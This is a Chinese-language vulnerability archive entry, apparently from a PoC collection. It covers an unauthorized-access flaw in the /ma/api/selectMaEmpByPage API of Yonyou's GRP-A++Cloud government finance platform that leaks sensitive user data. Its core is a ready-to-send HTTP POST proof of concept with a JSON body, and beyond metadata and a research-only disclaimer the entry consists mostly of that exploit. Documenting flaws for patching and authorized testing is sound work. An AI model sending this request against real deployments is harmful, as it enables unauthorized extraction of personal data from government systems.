---
title: 用友政务 GRP-A++Cloud政府财务云 /ma/api/selectMaEmpByPage 未授权访问漏洞
cve: ''
severity: 中危
type: 未授权访问
vendor: 用友
product: 用友政务GRP-A++Cloud
published: '2024-05-21'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/0757efc4-0260-4faf-8223-99b19f19029a
biupoc_url: https://poc.biu.life/ti/BDJRHAsEUAVPwgtTZoRUT05q37xuByKgNoI4NSEpah4EoynrRxzIUZEMA7B-OvhpnQkjMySG-iR2496tRKLOpmjHtEp7nV6l_TCmn6N3eiu5dFRK0WNcni4zfnyqGx8AWRY4f9qvhsMN86xOl_q7mIo
references: []
---

# 用友政务 GRP-A++Cloud政府财务云 /ma/api/selectMaEmpByPage 未授权访问漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BDJRHAsEUAVPwgtTZoRUT05q37xuByKgNoI4NSEpah4EoynrRxzIUZEMA7B-OvhpnQkjMySG-iR2496tRKLOpmjHtEp7nV6l_TCmn6N3eiu5dFRK0WNcni4zfnyqGx8AWRY4f9qvhsMN86xOl_q7mIo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：未授权访问
- **影响产品**：用友政务GRP-A++Cloud
- **收录日期**：2024-05-21
- **PoC 状态**：Public

## 描述

用友政务 GRP-A++Cloud政府财务云 /ma/api/selectMaEmpByPage 未授权访问漏洞,泄漏用户敏感信息

## PoC

```http
POST /ma/api/selectMaEmpByPage HTTP/1.1
Accept-Encoding: gzip
Connection: close
Content-Length: 70
Content-Type: application/json
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

{"rgCode":"","setYear":"2024","agencyCode":"","orgCode":"","query":""}
```

独立文件：[`pocs/2024/2024_用友政务-grp-a-cloud政府财务云-ma-api-selectmaempbypage-未授权访问漏洞.http`](../../pocs/2024/2024_用友政务-grp-a-cloud政府财务云-ma-api-selectmaempbypage-未授权访问漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/0757efc4-0260-4faf-8223-99b19f19029a
- 无
